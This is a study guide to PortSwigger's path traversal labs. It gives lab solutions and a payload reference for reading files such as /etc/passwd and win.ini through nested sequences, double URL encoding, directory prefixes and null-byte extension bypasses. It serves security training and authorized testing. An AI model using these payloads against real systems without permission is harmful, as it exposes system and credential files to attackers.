# Path Traversal – PortSwigger Solutions & Payload Reference

## 1. Where to Test

Path traversal vulnerabilities commonly occur in parameters that control which file an application reads, displays, downloads, or processes.

### Common Parameter Types

| Parameter | Example |
|---|---|
| `filename` | `?filename=image.png` |
| `file` | `?file=report.pdf` |
| `path` | `?path=images/photo.png` |
| `document` | `?document=invoice.pdf` |
| `image` | `?image=profile.png` |
| `download` | `?download=manual.pdf` |
| `folder` | `?folder=uploads` |
| `template` | `?template=home.html` |
| `page` | `?page=about.html` |
| `attachment` | `?attachment=document.pdf` |
| `filePath` | `?filePath=images/logo.png` |

### Common Places to Inspect

1. Image loading requests.
2. File download functionality.
3. Document preview functionality.
4. Profile picture uploads and retrieval.
5. Report generation.
6. File import/export functionality.
7. Template or theme selection.
8. API endpoints that accept filenames or file paths.

**Burp Suite Tip:** Check GET parameters, POST parameters, JSON properties, and relevant HTTP headers. Look for values that appear to identify a file or directory.

---

## 2. Apprentice – PortSwigger Solutions

### Lab 1: Basic Path Traversal

**Payload:**
```text
../../../etc/passwd
```

**Explanation:**
- `../` moves one directory up.
- Repeating it moves outside the intended directory.
- `/etc/passwd` is the target Linux file.

---

## 3. Practitioner – PortSwigger Solutions

### Lab 2: Absolute Path

**Payload:**
```text
/etc/passwd
```

**Explanation:**
- Uses an absolute file path.
- Does not require navigating through parent directories.

### Lab 3: Nested Traversal Sequences

**Payload:**
```text
....//....//....//etc/passwd
```

**Explanation:**
- Uses nested traversal sequences.
- Can bypass filters that remove `../` only once.
- After filtering, the remaining characters can form traversal sequences.

### Lab 4: Double URL Encoding

**Payload:**
```text
..%252f..%252f..%252f/etc/passwd
```

**Explanation:**
- `%252f` represents a double-encoded `/`.
- First decoding: `%252f` becomes `%2f`.
- Second decoding: `%2f` becomes `/`.
- Can bypass filters that inspect the parameter before complete decoding.

### Lab 5: Absolute Path with Directory Prefix

**Payload:**
```text
/var/www/images/../../../etc/passwd
```

**Explanation:**
- Starts with the expected image directory.
- Uses parent-directory navigation.
- Attempts to escape the image directory and reach `/etc/passwd`.

### Lab 6: Null Byte Extension Bypass

**Payload:**
```text
../../../etc/passwd%00.png
```

**Explanation:**
- `%00` represents a null byte.
- Historically, some file-handling functions treated it as the end of a filename.
- Could bypass extension checks such as `.png`.
- Primarily relevant to older vulnerable environments.

---

## 4. Additional Payload Reference

These are useful variations to recognize in authorized testing environments.

### A. Relative Traversal

```text
../
../../
../../../
../../../../
../../../../../
```

### B. Windows Path Traversal

```text
..\..\..\windows\win.ini
```

Windows commonly uses backslashes as path separators.

### C. URL-Encoded Traversal

```text
%2e%2e%2f
%2e%2e%2f%2e%2e%2f
```

These represent URL-encoded traversal characters.

### D. Backslash Encoding

```text
%2e%2e%5c
%2e%2e%5c%2e%2e%5c
```

`%5c` represents a backslash.

---

## 5. Testing Checklist

- [ ] Identify parameters that accept filenames.
- [ ] Inspect image and document requests.
- [ ] Check GET and POST parameters.
- [ ] Inspect JSON request properties.
- [ ] Identify whether the application uses Linux or Windows paths.
- [ ] Check how the application handles URL encoding.
- [ ] Observe whether the application normalizes or rejects traversal sequences.
- [ ] Check whether file extensions are enforced.
- [ ] Record the vulnerable parameter and the observed response.

---

## 6. Key Takeaways

| Technique | Main Purpose |
|---|---|
| Relative path | Navigate outside the intended directory |
| Absolute path | Specify a complete file path |
| Nested sequences | Bypass simple traversal filtering |
| Double encoding | Exploit inconsistent decoding |
| Directory prefix | Escape an expected directory |
| Null byte | Exploit legacy filename handling |
| Windows separators | Test Windows-specific path handling |

**Main Lesson:** Path traversal occurs when an application allows user-controlled input to access files outside its intended directory.

**Testing Tools:** Burp Suite Repeater, Burp Suite Intruder, and browser Developer Tools.
